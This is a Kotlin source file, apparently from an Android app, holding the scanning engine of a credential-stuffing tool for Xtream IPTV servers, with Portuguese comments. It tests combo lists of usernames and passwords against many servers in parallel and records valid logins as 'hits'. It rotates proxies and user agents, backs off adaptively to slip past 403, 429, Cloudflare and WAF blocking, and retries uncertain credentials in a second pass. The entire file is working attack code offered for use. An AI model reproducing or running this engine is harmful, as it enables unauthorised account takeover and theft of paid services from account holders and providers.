package com.ascan.ascanagent.data

import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.asCoroutineDispatcher
import kotlinx.coroutines.cancel
import kotlinx.coroutines.channels.Channel
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import kotlinx.coroutines.sync.Mutex
import kotlinx.coroutines.sync.withLock
import java.util.Collections
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.Executors
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicInteger
import java.util.concurrent.atomic.AtomicLong

class ScannerEngine {

    private var job: kotlinx.coroutines.Job? = null
    private val paused = AtomicBoolean(false)
    private val stopped = AtomicBoolean(true)
    /** Geracao do scan: hit de scan parado/antigo nao vaza p/ lista nova. */
    private val generation = AtomicInteger(0)

    var onStats: ((ScanStats) -> Unit)? = null
    var onHit: ((Hit) -> Unit)? = null
    var onLog: ((String) -> Unit)? = null
    var onServerStatus: ((List<ServerStatus>) -> Unit)? = null
    var onFinished: (() -> Unit)? = null

    fun isRunning(): Boolean = !stopped.get()
    fun isPaused(): Boolean = paused.get()

    fun start(
        servers: List<String>,
        combos: List<ComboSlot>,
        threads: Int,
        mode: AtkMode,
        proxies: List<String> = emptyList(),
        order: ScanOrder = ScanOrder.SEQUENCIAL,
        comboMode: ComboMode = ComboMode.FILA,
        nick: String = ""
    ) {
        stop()
        val gen = generation.incrementAndGet()
        stopped.set(false)
        paused.set(false)

        if (combos.isEmpty()) {
            onLog?.invoke("Nenhum combo carregado")
            onFinished?.invoke()
            return
        }

        val checks = AtomicInteger(0)
        val hits = AtomicInteger(0)
        val unlimited = AtomicInteger(0)
        val e403 = AtomicInteger(0)
        val e429 = AtomicInteger(0)
        val timeouts = AtomicInteger(0)
        val startMs = System.currentTimeMillis()
        val proxyIdx = AtomicInteger(0)
        val serverHits = ConcurrentHashMap<String, AtomicInteger>()
        val serverChecks = ConcurrentHashMap<String, AtomicInteger>()
        val serverState = ConcurrentHashMap<String, String>()
        val serverDetail = ConcurrentHashMap<String, String>()
        val consecutiveTo = ConcurrentHashMap<String, AtomicInteger>()
        val consecutive403 = ConcurrentHashMap<String, AtomicInteger>()
        val alive200 = ConcurrentHashMap<String, Boolean>()
        val badProxies = ConcurrentHashMap<String, AtomicInteger>()
        /** host -> fim da pausa (ms). Substitui o PROT_HARD definitivo. */
        val cooldownUntil = ConcurrentHashMap<String, Long>()
        /** host -> instante do ultimo 429 (ms); da uma folga mesmo com hits. */
        val last429Ms = ConcurrentHashMap<String, AtomicLong>()
        /** host -> falhas seguidas via proxy; em 3, o host volta p/ direto. */
        val proxyFailStreak = ConcurrentHashMap<String, AtomicInteger>()
        /** host -> ate quando nao usar proxy (ms). */
        val proxyCooldownUntil = ConcurrentHashMap<String, Long>()
        /** host -> respondeu alguma vez (code != 0); sem resposta, a 2a
         * passada seria perda de tempo. */
        val responded = ConcurrentHashMap<String, AtomicBoolean>()
        /** host -> delay extra atual do modo Adaptativo (ms); sobe em
         * 429/403 e cai a cada resposta boa. */
        val adaptiveDelayMs = ConcurrentHashMap<String, AtomicLong>()
        val stateMutex = Mutex()
        val lastPushMs = AtomicLong(0)
        val finishedFired = AtomicBoolean(false)

        val hosts = servers.map { XtreamApi.normServer(it) }.distinct()
        hosts.forEach {
            serverHits[it] = AtomicInteger(0)
            serverChecks[it] = AtomicInteger(0)
            serverState[it] = if (order == ScanOrder.PARALELO) "SCAN" else "WAIT"
            serverDetail[it] = ""
            consecutiveTo[it] = AtomicInteger(0)
            consecutive403[it] = AtomicInteger(0)
            alive200[it] = false
            last429Ms[it] = AtomicLong(0)
            proxyFailStreak[it] = AtomicInteger(0)
            responded[it] = AtomicBoolean(false)
            adaptiveDelayMs[it] = AtomicLong(0)
        }

        data class Batch(val name: String, val items: List<Credential>)

        val batches: List<Batch> = when (comboMode) {
            ComboMode.FILA -> combos.map { Batch(it.name, it.items) }
            ComboMode.MISTURADO -> {
                // Dedup GLOBAL: a mesma credencial nos 2 arquivos era
                // testada 2x (a dedup era so por arquivo).
                val all = combos.flatMap { it.items }.distinct()
                val fmt = java.text.NumberFormat
                    .getInstance(java.util.Locale("pt", "BR")).format(all.size.toLong())
                listOf(
                    Batch(
                        if (combos.size == 1) combos[0].name
                        else "multi_${combos.size} · $fmt linhas (${combos.size} arquivos)",
                        all
                    )
                )
            }
        }

        val totalCreds = batches.sumOf { it.items.size }
        val totalWork = (hosts.size * totalCreds).coerceAtLeast(1)

        onLog?.invoke(
            "Start ${hosts.size} srv (${order.label}) | ${combos.size} combo(s) ${comboMode.label} | $totalCreds linhas | thr $threads | ${mode.label} | px ${proxies.size}"
        )

        val thr = threads.coerceIn(1, 64)
        val thrPerHost = if (order == ScanOrder.PARALELO) {
            (thr / hosts.size.coerceAtLeast(1)).coerceIn(2, 32)
        } else thr

        val poolSize = if (order == ScanOrder.PARALELO) {
            (thrPerHost * hosts.size).coerceIn(2, 64)
        } else thr
        val pool = Executors.newFixedThreadPool(poolSize)
        val dispatcher = pool.asCoroutineDispatcher()
        val scope = CoroutineScope(SupervisorJob() + dispatcher)

        var currentComboLabel = ""

        fun nextProxy(): String? {
            if (proxies.isEmpty()) return null
            var tries = 0
            while (tries < proxies.size) {
                val p = proxies[proxyIdx.getAndIncrement() % proxies.size]
                // Fora da rotacao apos 3 falhas (antes eram 4).
                if ((badProxies[p]?.get() ?: 0) < 3) return p
                tries++
            }
            return proxies[proxyIdx.getAndIncrement() % proxies.size]
        }

        /** Stats limitadas a ~2 atualizacoes/segundo (salvo quando forcar). */
        fun pushStats(force: Boolean = false) {
            val now = System.currentTimeMillis()
            if (!force && now - lastPushMs.get() < 500) return
            lastPushMs.set(now)
            val elapsed = ((System.currentTimeMillis() - startMs) / 1000).coerceAtLeast(1)
            try {
                onStats?.invoke(
                    ScanStats(
                        checks = checks.get(),
                        hits = hits.get(),
                        unlimited = unlimited.get(),
                        errors403 = e403.get(),
                        errors429 = e429.get(),
                        timeouts = timeouts.get(),
                        cpm = ((checks.get() * 60.0) / elapsed).toInt(),
                        progress = checks.get().toFloat() / totalWork,
                        elapsedSec = elapsed,
                        totalCombo = totalCreds,
                        proxies = proxies.size,
                        comboProgress = currentComboLabel
                    )
                )
                val ranking = hosts.map { h ->
                    val hc = serverHits[h]?.get() ?: 0
                    val sc = serverChecks[h]?.get() ?: 0
                    val st = when {
                        hc > 0 -> "ON"
                        else -> serverState[h] ?: "..."
                    }
                    val prog = if (totalCreds > 0) sc.toFloat() / totalCreds else 0f
                    ServerStatus(host = h, state = st, hits = hc, detail = serverDetail[h] ?: "", progress = prog.coerceIn(0f, 1f))
                }.sortedWith(
                    compareByDescending<ServerStatus> { it.hits }
                        .thenBy { hosts.indexOf(it.host) }
                )
                onServerStatus?.invoke(ranking)
            } catch (_: Exception) {
            }
        }

        fun fireFinishedOnce() {
            if (finishedFired.compareAndSet(false, true)) {
                try { onFinished?.invoke() } catch (_: Exception) {}
            }
        }

        suspend fun scanOneHost(server: String, idx: Int, combo: List<Credential>, comboName: String) {
            if (stopped.get()) return
            if (serverState[server] == "OFF" && (serverHits[server]?.get() ?: 0) == 0) {
                onLog?.invoke("→ Pulando $server (OFF)")
                return
            }
            // Cooldown expirado antes de comecar: limpa e retoma.
            val cdAtStart = cooldownUntil[server] ?: 0L
            if (serverState[server] == "COOLDOWN") {
                if (cdAtStart <= System.currentTimeMillis()) {
                    cooldownUntil.remove(server)
                    consecutive403[server]?.set(0)
                    stateMutex.withLock {
                        serverState[server] = "PROT"
                        serverDetail[server] = "retomando"
                    }
                    onLog?.invoke("↻ $server retomando após pausa")
                } else {
                    onLog?.invoke("→ Pulando $server (em pausa anti-bloqueio)")
                    return
                }
            }
            stateMutex.withLock {
                serverState[server] = "SCAN"
            }
            onLog?.invoke("→ Servidor ${idx + 1}/${hosts.size}: $server  [$comboName]")
            pushStats(force = true)

            // 2a passada: credenciais com resultado incerto (timeout, 403,
            // 429, 5xx, erro de rede) nao sao descartadas — voltam no fim
            // com outro UA e via proxy. So a negacao definitiva (200 +
            // inactive) conta como invalida.
            val requeueKeys = ConcurrentHashMap.newKeySet<String>()
            val requeueList = Collections.synchronizedList(mutableListOf<Credential>())
            val batchLabel = currentComboLabel
            fun isUncertain(r: XtreamApi.CheckResult): Boolean =
                r.code == 0 || r.code == 401 || r.code == 403 || r.code == 429 ||
                    r.code in 500..599 || r.err.contains("Timeout", true) ||
                    (r.code == 200 && r.err == "bad_json")

            val channel = Channel<Credential>(capacity = Channel.UNLIMITED)
            val producer = scope.launch {
                for (cred in combo) {
                    if (stopped.get()) break
                    channel.send(cred)
                }
                channel.close()
            }

            val workers = List(thrPerHost) {
                scope.launch {
                    while (true) {
                        if (stopped.get()) break
                        // Host OFF (timeouts seguidos, sem hit): para de
                        // consumir o combo inteiro ocupando as threads.
                        if (serverState[server] == "OFF" &&
                            (serverHits[server]?.get() ?: 0) == 0) break
                        // Pausa anti-bloqueio: espera ANTES de consumir a credencial,
                        // para nao perder linhas durante o cooldown.
                        val cd = cooldownUntil[server] ?: 0L
                        if (cd > System.currentTimeMillis()) {
                            delay(500)
                            continue
                        }
                        if (serverState[server] == "COOLDOWN" && cd > 0L) {
                            cooldownUntil.remove(server)
                            consecutive403[server]?.set(0)
                            stateMutex.withLock {
                                if (serverState[server] == "COOLDOWN") {
                                    serverState[server] = "PROT"
                                    serverDetail[server] = "retomando"
                                }
                            }
                            onLog?.invoke("↻ $server retomando após pausa")
                        }
                        while (paused.get() && !stopped.get()) delay(200)
                        if (stopped.get()) break
                        val cred = channel.receiveCatching().getOrNull() ?: break

                        // Folga apos 429 mesmo quando ja ha hits no host.
                        val since429 = System.currentTimeMillis() - (last429Ms[server]?.get() ?: 0L)
                        if (since429 < 5000) delay(1000)

                        // Adaptativo de verdade: o delay por host sobe
                        // sozinho em 429/403 e cai a cada resposta boa.
                        val extraDelay = if (mode == AtkMode.ADAPTATIVO) {
                            adaptiveDelayMs[server]?.get() ?: 0L
                        } else if ((consecutiveTo[server]?.get() ?: 0) > 4) mode.delayMs + 150
                        else mode.delayMs
                        if (extraDelay > 0) delay(extraDelay)

                        // Proxy so quando o host esta em PROT e fora da pausa de proxy.
                        // Nao existe mais "grudar no proxy": a decisao e por credencial.
                        val pxCooldown = proxyCooldownUntil[server] ?: 0L
                        val needPx = proxies.isNotEmpty() &&
                            serverState[server] == "PROT" &&
                            pxCooldown <= System.currentTimeMillis()
                        val proxy = if (needPx) nextProxy() else null

                        var result = XtreamApi.check(
                            server, cred.user, cred.pass,
                            timeoutSec = if (proxy != null) mode.timeoutSec.coerceAtMost(5) else mode.timeoutSec,
                            proxyUrl = proxy,
                            retries = mode.retries,
                            jitterMs = mode.jitterMs
                        )

                        // 403/429 no direto: tenta 1x via proxy na mesma credencial.
                        if (proxy == null && proxies.isNotEmpty() && (
                                result.code == 403 || result.code == 429 ||
                                    result.err.contains("403") || result.err.contains("429")
                                )
                        ) {
                            val px = nextProxy()
                            if (px != null) {
                                result = XtreamApi.check(
                                    server, cred.user, cred.pass,
                                    timeoutSec = mode.timeoutSec.coerceAtMost(5),
                                    proxyUrl = px,
                                    retries = mode.retries,
                                    jitterMs = mode.jitterMs
                                )
                            }
                        }

                        // Proxy falhou: conta p/ saude do proxy e do host.
                        if (proxy != null && !result.hit) {
                            val pxFailed = result.err.contains("Timeout", true) ||
                                result.code == 0 || result.code == 403 || result.code == 429
                            if (pxFailed) {
                                badProxies.getOrPut(proxy) { AtomicInteger(0) }.incrementAndGet()
                                val streak = proxyFailStreak[server]?.incrementAndGet() ?: 1
                                if (streak >= 3) {
                                    // 3 falhas seguidas via proxy: host volta p/ direto por 60s.
                                    proxyCooldownUntil[server] = System.currentTimeMillis() + 60_000
                                    proxyFailStreak[server]?.set(0)
                                    onLog?.invoke("↩ $server voltando p/ direto (proxy falhou 3x)")
                                }
                                val direct = XtreamApi.check(
                                    server, cred.user, cred.pass,
                                    timeoutSec = mode.timeoutSec,
                                    proxyUrl = null,
                                    retries = 1,
                                    jitterMs = mode.jitterMs
                                )
                                if (direct.hit || direct.code in listOf(200, 403, 429)) {
                                    result = direct
                                }
                            } else {
                                proxyFailStreak[server]?.set(0)
                            }
                        }

                        val n = checks.incrementAndGet()
                        serverChecks[server]?.incrementAndGet()
                        if (result.code != 0) responded[server]?.set(true)
                        when {
                            result.hit -> {
                                consecutiveTo[server]?.set(0)
                                consecutive403[server]?.set(0)
                                proxyFailStreak[server]?.set(0)
                                alive200[server] = true
                                if (mode == AtkMode.ADAPTATIVO) {
                                    val ad = adaptiveDelayMs[server]
                                    if (ad != null) ad.set(maxOf(0, ad.get() - 200))
                                }
                                val hit = XtreamApi.buildHit(
                                    server, cred.user, cred.pass, result.data, comboName, nick,
                                    scheme = result.scheme
                                )
                                hits.incrementAndGet()
                                if (hit.unlimited) unlimited.incrementAndGet()
                                serverHits[server]?.incrementAndGet()
                                stateMutex.withLock {
                                    serverState[server] = "ON"
                                    serverDetail[server] = "hit"
                                }
                                if (gen == generation.get()) try { onHit?.invoke(hit) } catch (_: Exception) {}
                            }
                            result.code == 403 || result.err.contains("403") -> {
                                consecutiveTo[server]?.set(0)
                                val c403 = consecutive403[server]?.incrementAndGet() ?: 1
                                e403.incrementAndGet()
                                if (mode == AtkMode.ADAPTATIVO) {
                                    val ad = adaptiveDelayMs[server]
                                    if (ad != null) ad.set(minOf(ad.get() + 400, 6000))
                                }
                                val kindTxt = when (result.block) {
                                    "cloudflare" -> "Cloudflare"
                                    "waf" -> "WAF"
                                    else -> "403"
                                }
                                stateMutex.withLock {
                                    if ((serverHits[server]?.get() ?: 0) == 0) {
                                        if (c403 >= 30) {
                                            // Antes era PROT_HARD (abandono definitivo).
                                            // Agora: pausa de 60s e 1 credencial de teste p/ retomar.
                                            serverState[server] = "COOLDOWN"
                                            serverDetail[server] = "$kindTxt · pausa 60s"
                                            cooldownUntil[server] = System.currentTimeMillis() + 60_000
                                            onLog?.invoke("⏸ $server em pausa 60s ($kindTxt, 30× 403)")
                                        } else {
                                            serverState[server] = "PROT"
                                            serverDetail[server] = kindTxt
                                        }
                                    }
                                }
                            }
                            result.code == 429 || result.err.contains("429") -> {
                                consecutiveTo[server]?.set(0)
                                e429.incrementAndGet()
                                last429Ms[server]?.set(System.currentTimeMillis())
                                if (mode == AtkMode.ADAPTATIVO) {
                                    val ad = adaptiveDelayMs[server]
                                    if (ad != null) ad.set(minOf(ad.get() + 1500, 12000))
                                }
                                stateMutex.withLock {
                                    if ((serverHits[server]?.get() ?: 0) == 0) {
                                        // Pausa o host por 30s em vez de continuar batendo.
                                        serverState[server] = "COOLDOWN"
                                        serverDetail[server] = "429 · pausa 30s"
                                        cooldownUntil[server] = System.currentTimeMillis() + 30_000
                                    }
                                }
                            }
                            result.err.contains("Timeout", true) || result.code == 0 -> {
                                timeouts.incrementAndGet()
                                val cto = consecutiveTo[server]?.incrementAndGet() ?: 1
                                if (cto >= 8 && alive200[server] != true &&
                                    (serverHits[server]?.get() ?: 0) == 0
                                ) {
                                    stateMutex.withLock {
                                        if (serverState[server] !in listOf("ON", "PROT", "COOLDOWN")) {
                                            serverState[server] = "OFF"
                                            serverDetail[server] = "timeouts"
                                        }
                                    }
                                }
                            }
                            result.code == 200 -> {
                                consecutiveTo[server]?.set(0)
                                consecutive403[server]?.set(0)
                                alive200[server] = true
                                if (mode == AtkMode.ADAPTATIVO) {
                                    val ad = adaptiveDelayMs[server]
                                    if (ad != null) ad.set(maxOf(0, ad.get() - 200))
                                }
                                stateMutex.withLock {
                                    if ((serverHits[server]?.get() ?: 0) == 0 &&
                                        serverState[server] != "PROT"
                                    ) {
                                        serverState[server] = "ON"
                                        serverDetail[server] = "vivo"
                                    }
                                }
                            }
                        }

                        // Resultado incerto nao e "senha errada": a
                        // credencial volta na 2a passada (max 500/host).
                        if (isUncertain(result) && requeueList.size < 500) {
                            val key = "${cred.user}:${cred.pass}"
                            if (requeueKeys.add(key)) requeueList.add(cred)
                        }
                        if (n % 8 == 0 || result.hit) pushStats()
                    }
                }
            }

            producer.join()
            workers.forEach { it.join() }
            if (stopped.get()) return

            // 2a passada: credenciais incertas com timeout maior e via
            // proxy quando houver (outro UA a cada tentativa, como sempre).
            // So roda se o host respondeu algo — servidor morto nao volta.
            if (requeueList.isNotEmpty() && (responded[server]?.get() == true) &&
                serverState[server] != "OFF"
            ) {
                val second = requeueList.toList()
                currentComboLabel = "2ª passada: ${second.size} incertas"
                onLog?.invoke("↻ $server 2ª passada: ${second.size} credenciais incertas")
                pushStats(force = true)
                val ch2 = Channel<Credential>(capacity = Channel.UNLIMITED)
                val prod2 = scope.launch {
                    for (cred in second) {
                        if (stopped.get()) break
                        ch2.send(cred)
                    }
                    ch2.close()
                }
                val workers2 = List(minOf(thrPerHost, 8).coerceAtLeast(1)) {
                    scope.launch {
                        while (true) {
                            if (stopped.get()) break
                            while (paused.get() && !stopped.get()) delay(200)
                            if (stopped.get()) break
                            val cred = ch2.receiveCatching().getOrNull() ?: break
                            val px = if (proxies.isNotEmpty()) nextProxy() else null
                            val r2 = XtreamApi.check(
                                server, cred.user, cred.pass,
                                timeoutSec = mode.timeoutSec + 4,
                                proxyUrl = px,
                                retries = 2,
                                jitterMs = mode.jitterMs
                            )
                            val n2 = checks.incrementAndGet()
                            serverChecks[server]?.incrementAndGet()
                            if (r2.hit) {
                                consecutiveTo[server]?.set(0)
                                consecutive403[server]?.set(0)
                                alive200[server] = true
                                val hit = XtreamApi.buildHit(
                                    server, cred.user, cred.pass, r2.data,
                                    comboName, nick, scheme = r2.scheme
                                )
                                hits.incrementAndGet()
                                if (hit.unlimited) unlimited.incrementAndGet()
                                serverHits[server]?.incrementAndGet()
                                stateMutex.withLock {
                                    serverState[server] = "ON"
                                    serverDetail[server] = "hit"
                                }
                                if (gen == generation.get()) try { onHit?.invoke(hit) } catch (_: Exception) {}
                            } else if (r2.code == 429) {
                                e429.incrementAndGet()
                                last429Ms[server]?.set(System.currentTimeMillis())
                            } else if (r2.code == 403) {
                                e403.incrementAndGet()
                            } else if (r2.code == 0 || r2.err.contains("Timeout", true)) {
                                timeouts.incrementAndGet()
                            }
                            if (n2 % 8 == 0 || r2.hit) pushStats()
                        }
                    }
                }
                prod2.join()
                workers2.forEach { it.join() }
                if (stopped.get()) return
                currentComboLabel = batchLabel
            }

            val hc = serverHits[server]?.get() ?: 0
            stateMutex.withLock {
                when {
                    hc > 0 -> {
                        serverState[server] = "ON"
                        serverDetail[server] = "hits"
                    }
                    serverState[server] == "PROT" || serverState[server] == "COOLDOWN" -> {}
                    serverState[server] == "OFF" -> {}
                    alive200[server] == true -> {
                        serverState[server] = "DONE"
                        serverDetail[server] = "sem hit"
                    }
                    else -> {
                        if ((consecutiveTo[server]?.get() ?: 0) >= 6) {
                            serverState[server] = "OFF"
                            serverDetail[server] = "sem resposta"
                        } else {
                            serverState[server] = "DONE"
                            serverDetail[server] = "fim"
                        }
                    }
                }
            }
            onLog?.invoke("✓ Fim $server | ${serverState[server]} | hits $hc | $comboName")
            pushStats(force = true)
        }

        suspend fun runBatch(batch: Batch, batchIdx: Int) {
            currentComboLabel = "Combo ${batchIdx + 1}/${batches.size}: ${batch.name}"
            onLog?.invoke("━━ $currentComboLabel (${batch.items.size} linhas) ━━")
            hosts.forEach { h ->
                if ((serverHits[h]?.get() ?: 0) == 0 && serverState[h] !in listOf("OFF", "COOLDOWN")) {
                    serverState[h] = if (order == ScanOrder.PARALELO) "SCAN" else "WAIT"
                }
                consecutiveTo[h]?.set(0)
                consecutive403[h]?.set(0)
                serverChecks[h]?.set(0)
            }
            // Servidores com hits recentes primeiro: no modo Sequencial a
            // ordem de teste usa o ranking (quem ja deu hit vai antes).
            val orderedHosts = if (order == ScanOrder.SEQUENCIAL) {
                hosts.sortedByDescending { serverHits[it]?.get() ?: 0 }
            } else hosts
            if (order == ScanOrder.PARALELO) {
                val jobs = hosts.mapIndexed { idx, server ->
                    scope.launch { scanOneHost(server, idx, batch.items, batch.name) }
                }
                jobs.forEach { it.join() }
            } else {
                for ((idx, server) in orderedHosts.withIndex()) {
                    if (stopped.get()) break
                    if (serverState[server] == "OFF" && (serverHits[server]?.get() ?: 0) == 0) {
                        onLog?.invoke("→ Pulando $server (${serverState[server]})")
                        continue
                    }
                    scanOneHost(server, idx, batch.items, batch.name)
                    if (idx < orderedHosts.lastIndex && !stopped.get()) {
                        onLog?.invoke("→ Proximo host: ${orderedHosts[idx + 1]}")
                    }
                }
            }
        }

        job = scope.launch {
            try {
                for ((bIdx, batch) in batches.withIndex()) {
                    if (stopped.get()) break
                    runBatch(batch, bIdx)
                    if (bIdx < batches.lastIndex && !stopped.get()) {
                        onLog?.invoke("→ Proximo combo: ${batches[bIdx + 1].name}")
                    }
                }

                stopped.set(true)
                val elapsed = ((System.currentTimeMillis() - startMs) / 1000).coerceAtLeast(1)
                try {
                    onStats?.invoke(
                        ScanStats(
                            checks = checks.get(),
                            hits = hits.get(),
                            unlimited = unlimited.get(),
                            errors403 = e403.get(),
                            errors429 = e429.get(),
                            timeouts = timeouts.get(),
                            cpm = ((checks.get() * 60.0) / elapsed).toInt(),
                            progress = 1f,
                            elapsedSec = elapsed,
                            totalCombo = totalCreds,
                            proxies = proxies.size,
                            comboProgress = "Concluído"
                        )
                    )
                    onLog?.invoke("Fim total | Hits ${hits.get()} | Checks ${checks.get()}")
                    fireFinishedOnce()
                } catch (_: Exception) {
                }
            } finally {
                // O pool e o scope SEMPRE sao encerrados — antes so rodavam no
                // fim normal; ao apertar PARAR as threads vazavam.
                // (onFinished NAO vai aqui: no PARAR quem atualiza a UI e o
                // ViewModel.stop(); disparar aqui poderia desligar um scan
                // novo que comecou logo depois do stop().)
                stopped.set(true)
                try { scope.cancel() } catch (_: Exception) {}
                pool.shutdownNow()
            }
        }
    }

    fun pause() {
        paused.set(true)
        onLog?.invoke("Pausado")
    }

    fun resume() {
        paused.set(false)
        onLog?.invoke("Retomado")
    }

    fun stop() {
        generation.incrementAndGet()
        stopped.set(true)
        paused.set(false)
        job?.cancel()
        job = null
    }
}
